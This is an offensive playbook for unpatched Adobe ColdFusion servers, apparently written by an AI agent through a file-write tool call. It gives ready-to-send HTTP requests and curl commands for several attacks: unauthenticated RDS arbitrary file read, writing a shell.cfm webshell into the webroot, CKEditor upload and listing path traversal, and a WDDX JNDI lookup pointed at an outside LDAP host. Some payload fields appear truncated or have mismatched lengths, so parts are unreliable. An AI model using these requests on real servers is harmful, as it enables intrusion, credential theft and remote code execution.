# Adobe ColdFusion Field Playbook

## Scope, versions, and preconditions

| Item | Value |
|---|---|
| Product | Adobe ColdFusion (Java-based app server executing CFML) |
| Bulletin | APSB26-68 |
| Affected 2025 line | ColdFusion 2025 Update 9 and earlier |
| Affected 2023 line | ColdFusion 2023 Update 20 and earlier |
| Fixed releases | 2025 Update 10, 2023 Update 21 |
| Root causes | Server-side path traversal, unsafe file upload |
| Fingerprint artifacts | `.cfm` / `.cfc` resources, `/CFIDE/`, `/cf_scripts/` |

**Preconditions per technique — do not skip these.**

| Technique | Required access / config | Unpatched-only? |
|---|---|---|
| Version fingerprinting | Network access to the instance | No |
| RDS FILEIO read/write/rename/remove/existence/create/dir-list | Remote Development Services **enabled**; RDS authentication/security **disabled** in the researchers' test configuration; network reach to the RDS listener (commonly port 8500) | Yes (path checks added by the patch) |
| CKEditor upload traversal | Administrator has **enabled uploads** in the bundled file manager (upload, directory creation, and navigation are disabled by default); endpoint reachable **without authentication** | Yes (patch added prohibited extensions) |
| CKEditor directory-listing traversal | Administrator has **enabled directory navigation** | Yes |
| `_cfclient` WDDX bean instantiation | Reachable CFC that processes `argumentCollection`; vulnerable build for the specific `struct type` handling | Yes, and **version-specific** — published fixes and later bypasses differ per update |
| Patch-behavior review | Access to the patched source/jar for `RdsFileSecurity.resolveCanonical()` | N/A |

Note on RDS framing: the body begins with a field count followed by a colon. Each field is encoded as a four-byte pad, its decimal byte length, a colon, and exactly that many raw bytes. Compute lengths **after** encoding the payload — a wrong value shifts parsing of every subsequent field.

```
:0000 : 0000 : ...
```

## Fingerprinting the major version

**When to use:** first step on any ColdFusion-looking host; establishes which release to test against before touching exploitation paths.

**Actions**

1. Locate the instance root. Probe `.cfm`/`.cfc` resources and the `/CFIDE/` and `/cf_scripts/` paths; also try lowercase `/cfide/`.
2. Request the static administrator login images. They differ per major release and are served as a `200` response body.
3. Compare the MD5 of the response body against the table below.
4. Record the matched major version and the applied update level (via the admin console or `/CFIDE/administrator/enter.cfm`).

**Image paths:** `/CFIDE/administrator/images/mx_login.gif`, `background.jpg`, `componentutilslogin.jpg`

| Version | MD5 |
|---|---|
| MX 7 | cb594e69af5ba15bca453f76aca53615 |
| 8 | da07693b70ddbac5bc0d8bf98d4a3539 |
| 9 | c0757351b00f7ecf35a035c976068d12 |
| 10 | a4c81b7a6283b2fc9b36848fa0cae83c |
| 11 | 7f024de9f480481ca03049e0d66679d6 |
| 2016 | f1281b6866aef66e35dc36fe4f0bf990 |
| 2018 | 92ef6ee3c4d1700e3cca797b19d3e7ba |
| 2021 | a88530d7f1980412dac076de732a4e86 |

**Command**

```bash
for f in mx_login.gif background.jpg componentutilslogin.jpg; do
curl -sk "https://cf.target/CFIDE/administrator/images/$f" | md5sum
done
```

## RDS FILEIO filesystem RPC

**When to use:** RDS is enabled and unauthenticated — this yields the broadest primitive set (read, write, move, delete, mkdir, dir-list) in one interface.

**Actions**

1. Confirm RDS reachability on the RDS port and confirm the `ide.cfm` endpoint answers.
2. POST to `/CFIDE/main/ide.cfm` with `ACTION=FILEIO`; the `ACTION` parameter selects the servlet, and `FILEIO` reaches filesystem operations.
3. Build each field as pad + decimal byte length + colon + exactly that many raw bytes; encode payload first, then set lengths.
4. Choose the operator from the FILEIO set: `READ`, `WRITE`, `RENAME`, `REMOVE`, `EXISTENCE`, `CREATE`, `CF_DIRECTORY`.
5. Use absolute paths to the target OS. In vulnerable builds attacker-controlled names reached Java `File` objects without the path checks added by the patch, so one weakness yields every primitive.

| Operator | Effect | Typical use |
|---|---|---|
| `READ` | Return file bytes, length-prefixed | Collect `win.ini`, config, source |
| `WRITE` | Create/overwrite file at path | Drop CFML into the webroot |
| `RENAME` | Move a file | Stage into an executable location |
| `REMOVE` | Delete a file | Cleanup / DoS validation |
| `EXISTENCE` | Boolean existence check | Enumerate paths |
| `CREATE` | Create a directory | Prepare drop location |
| `CF_DIRECTORY` | List directory contents | Discover webroot, apps, config |

Responses are length-prefixed; file data is readable with the **ColdFusion service identity** permissions.

### Arbitrary file read

**When to use:** need to read server-side files (config, source, credentials) with the service account's rights.

**Actions**

1. Set the field count to `2`.
2. Field 1: absolute Windows path.
3. Field 2: `READ` operator.
4. Parse the length-prefixed response; content is returned as the service identity can read it.

```http
POST /CFIDE/main/ide.cfm?ACTION=FILEIO HTTP/1.1
Host: TARGET:8500
Content-Type: application/octet-stream

2:000018:C:\Windows\win.ini00004:READ
```

### Arbitrary write to CFML execution

**When to use:** confirmed arbitrary write; need code execution in the ColdFusion service context.

**Actions**

1. Confirm the served document root path (from `CF_DIRECTORY` listing or installation layout).
2. Set the field count to `4`: destination path, `WRITE`, content length, content.
3. Write the CFML payload into the document root as `.cfm`.
4. Request the written template to execute CFML as the ColdFusion service account.

```http
POST /CFIDE/main/ide.cfm?ACTION=FILEIO HTTP/1.1
Host: TARGET:8500
Content-Type: application/octet-stream

4:000043:C:\ColdFusion2025\cfusion\wwwroot\shell.cfm00005:WRITE00001:000097: #o#
```

```http
GET /shell.cfm HTTP/1.1
Host: TARGET:8500
```

## CKEditor file-manager upload traversal

**When to use:** uploads enabled in the bundled file manager; the tested upload endpoint is reachable without authentication and accepts a client-controlled multipart `path`.

**Actions**

1. Verify the file manager's upload/creation/navigation toggles in the admin console. All are off by default — the technique fails if uploads stay disabled.
2. Confirm the upload endpoint responds unauthenticated.
3. Put parent-directory components in the multipart `path` field so the traversal escapes the configured file-manager root.
4. During validation use an inert marker file, not a live payload. In the researchers' Windows test the uploaded file was written by **SYSTEM** — impact depends on where it lands and whether the destination executes or deploys the uploaded type.
5. Confirm the landed path. The patch also added `jspf`, `cfmail`, and `war` to the prohibited-extension list, so those extensions are the historical soft spots and are now blocked.

**Endpoint:** `/cf_scripts/scripts/ajax/ckeditor/plugins/filemanager/upload.cfm`

```bash
curl -sk 'https://TARGET/cf_scripts/scripts/ajax/ckeditor/plugins/filemanager/upload.cfm' \
-F 'path=home/../../../../../../../../ColdFusion2025/cfusion/wwwroot/' \
-F 'file=@poc.war;type=application/octet-stream'
```

### CKEditor directory-listing traversal

**When to use:** directory navigation is enabled; use it to map the install root, applications, backups, and config directories before choosing an upload destination.

**Actions**

1. Confirm navigation is enabled (off by default).
2. Call `getfmfiles` on the filemanager CFC with a `path` built from repeated parent segments.
3. Read the returned listing for install paths, app roots, backups, and configuration directories.

```http
GET /cf_scripts/scripts/ajax/ckeditor/plugins/filemanager/filemanager.cfc?method=getfmfiles&path=../../../../../../../../ColdFusion2025/ HTTP/1.1
Host: TARGET:8500
```

## `_cfclient` argumentCollection WDDX bean instantiation

**When to use:** a CFC is invoked with `_cfclient=true` and the target build still parses a non-JSON `argumentCollection` as WDDX.

**Actions**

1. Find a reachable CFC that processes `argumentCollection`. Example entry point: `/CFIDE/adminapi/accessmanager.cfc?method=foo&_cfclient=true`.
2. Understand the parsing behavior in vulnerable builds: a `<struct type='...'>` drops the first and last characters of the type (e.g. `Lclass;` signature), loads that class with a **no-argument constructor**, then calls a setter for each `<var name='...'>` — a "set arbitrary bean properties" primitive.
3. To achieve JNDI lookup, target `com.sun.rowset.JdbcRowSetImpl`: set `dataSourceName` to an attacker URL, then set `autoCommit` to `true`.
4. Validate safely: point `dataSourceName` at an out-of-band DNS name you control and watch for the lookup rather than using a live callback payload.
5. Check the exact fix status. Published fixes and later bypasses were **version-specific** — do not assume identical behavior across ColdFusion updates, and do not assume identical behavior in unrelated WDDX parsers.

```http
POST /CFIDE/adminapi/accessmanager.cfc?method=foo&_cfclient=true HTTP/1.1
Host: cf.target
Content-Type: application/x-www-form-urlencoded

argumentCollection= ldap://oast.example/x
```

## Patch behavior review

**When to use:** assessing whether a patched instance still allows containment escapes, or validating that a fix addresses a finding before closing it.

**Actions**

1. Locate `RdsFileSecurity.resolveCanonical()` in the patched build.
2. Confirm the rejection list: empty paths, NUL bytes, and explicit `..` segments are rejected **before** `getCanonicalFile()` is returned.
3. Note the gap for the assessment: the method shows **no allowed-root comparison**, so canonicalization alone does not establish containment beneath an authorized root.

| Check | Patched behavior | Residual gap |
|---|---|---|
| Empty path | Rejected | — |
| NUL byte | Rejected | — |
| Explicit `..` segment | Rejected | — |
| Allowed-root comparison | Not present in the shown method | Canonicalization alone ≠ containment under an authorized root |
</content><path>/tmp/coldfusion-playbook.md</path></invoke>
</tool_call>
